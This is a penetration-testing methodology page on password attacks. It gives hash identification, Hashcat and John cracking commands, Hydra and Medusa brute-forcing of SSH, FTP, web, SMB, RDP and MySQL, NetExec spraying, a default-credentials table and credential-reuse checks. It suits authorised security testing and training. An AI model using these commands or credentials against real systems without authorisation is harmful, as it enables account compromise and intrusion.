# 08 · Password Attacks

> Phase goal: Recover plaintext credentials from hashes, brute-force services,
> or spray discovered passwords across the environment.

---

## Methodology

```
1. Identify hash type before cracking
2. Try default / common credentials manually first
3. Targeted wordlist before rockyou
4. Spray carefully — watch lockout policy
5. Reuse every cracked credential across all services
```

---

## Hash Identification

```bash
hashid <hash>
name-that-hash -t '<hash>'

# Common hash formats
# MD5         → 32 hex chars
# SHA1        → 40 hex chars
# SHA256      → 64 hex chars
# NTLM        → 32 hex chars (same length as MD5 — use context)
# bcrypt      → starts with $2b$ or $2a$
# SHA512crypt → starts with $6$
# MD5crypt    → starts with $1$
# NetNTLMv2   → <user>::<domain>:<challenge>:<response>
# Kerberoast (RC4) → $krb5tgs$23$...
# Kerberoast (AES) → $krb5tgs$17$... or $krb5tgs$18$...
```

---

## Hashcat

```bash
# Common modes
# -m 0      MD5
# -m 100    SHA1
# -m 1000   NTLM
# -m 1800   SHA512crypt ($6$)
# -m 500    MD5crypt ($1$)
# -m 3200   bcrypt ($2$)
# -m 5600   NetNTLMv2
# -m 13100  Kerberos TGS, RC4 (Kerberoast)
# -m 19600/19700  Kerberos TGS, AES128/256 (Kerberoast)
# -m 18200  Kerberos AS-REP (ASREPRoast)

# Dictionary attack
hashcat -m <mode> <hashfile> /usr/share/wordlists/rockyou.txt

# Dictionary + rules
hashcat -m <mode> <hashfile> /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule

# Brute force — mask attack
hashcat -m <mode> <hashfile> -a 3 ?u?l?l?l?l?d?d?d

# Show cracked
hashcat -m <mode> <hashfile> --show

# Masks
# ?l = lowercase a-z
# ?u = uppercase A-Z
# ?d = digit 0-9
# ?s = special chars
# ?a = all printable
```

---

## John the Ripper

```bash
# Auto-detect and crack
john <hashfile> --wordlist=/usr/share/wordlists/rockyou.txt

# Show cracked
john <hashfile> --show

# Specific format
john <hashfile> --format=NT --wordlist=/usr/share/wordlists/rockyou.txt
john <hashfile> --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt

# Convert files to john format
ssh2john id_rsa > id_rsa.hash
zip2john file.zip > zip.hash
pdf2john file.pdf > pdf.hash
keepass2john db.kdbx > keepass.hash
```

---

## Service Brute Forcing

### Hydra

```bash
# SSH
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ssh://$TARGET
hydra -L users.txt -P passwords.txt ssh://$TARGET

# FTP
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ftp://$TARGET

# HTTP POST form
hydra -l <user> -P /usr/share/wordlists/rockyou.txt \
  $TARGET http-post-form \
  "/login.php:username=^USER^&password=^PASS^:Invalid credentials"

# HTTP Basic Auth
hydra -l <user> -P /usr/share/wordlists/rockyou.txt \
  $TARGET http-get /admin

# SMB
hydra -l <user> -P /usr/share/wordlists/rockyou.txt smb://$TARGET

# RDP
hydra -l <user> -P /usr/share/wordlists/rockyou.txt rdp://$TARGET

# MySQL
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://$TARGET
```

### Medusa

```bash
medusa -h $TARGET -u <user> -P /usr/share/wordlists/rockyou.txt -M ssh
medusa -h $TARGET -U users.txt -P passwords.txt -M ftp
```

### NetExec — spray

```bash
# SMB spray — add --continue-on-success to not stop at first hit
nxc smb $TARGET -u users.txt -p '<password>' --continue-on-success

# Check lockout policy before spraying
nxc smb $TARGET -u <user> -p <pass> --pass-pol
```

---

## Default Credentials

> Always try these before brute-forcing.

| Service | Common defaults |
| --- | --- |
| Admin panels | admin:admin, admin:password, admin:admin123 |
| Tomcat | tomcat:tomcat, admin:admin |
| Jenkins | admin:admin, admin:password |
| PRTG | prtgadmin:prtgadmin |
| Webmin | admin:admin |
| MySQL | root:(blank), root:root |
| MSSQL | sa:(blank), sa:sa |
| Postgres | postgres:postgres |
| MongoDB | (no auth by default) |
| Redis | (no auth by default) |
| SNMP | community string: public, private |

---

## Credential Wordlists

```bash
# Best starting wordlists
/usr/share/wordlists/rockyou.txt                    # general
/usr/share/seclists/Passwords/Common-Credentials/   # short targeted lists
/usr/share/seclists/Passwords/darkweb2017-top10000.txt

# Custom wordlist from website
cewl http://$DOMAIN -d 3 -m 5 -o wordlist.txt

# Mutate wordlist with rules
hashcat --stdout wordlist.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt
```

---

## Credential Reuse Checklist

> Every cracked credential gets tested against every service.

```bash
# Test one credential across all services
nxc smb $TARGET -u <user> -p <pass>
nxc winrm $TARGET -u <user> -p <pass>
nxc ssh $TARGET -u <user> -p <pass>
evil-winrm -i $TARGET -u <user> -p <pass>
ssh <user>@$TARGET
```

---

## Checklist — Password Attacks Complete?

- [ ] Hash type identified correctly
- [ ] Default credentials tried first
- [ ] Targeted wordlist tried before rockyou
- [ ] Lockout policy checked before spraying
- [ ] All cracked creds tested against all services
- [ ] Findings documented in SysReptor

---

*[← Back to Index](./README.md)*
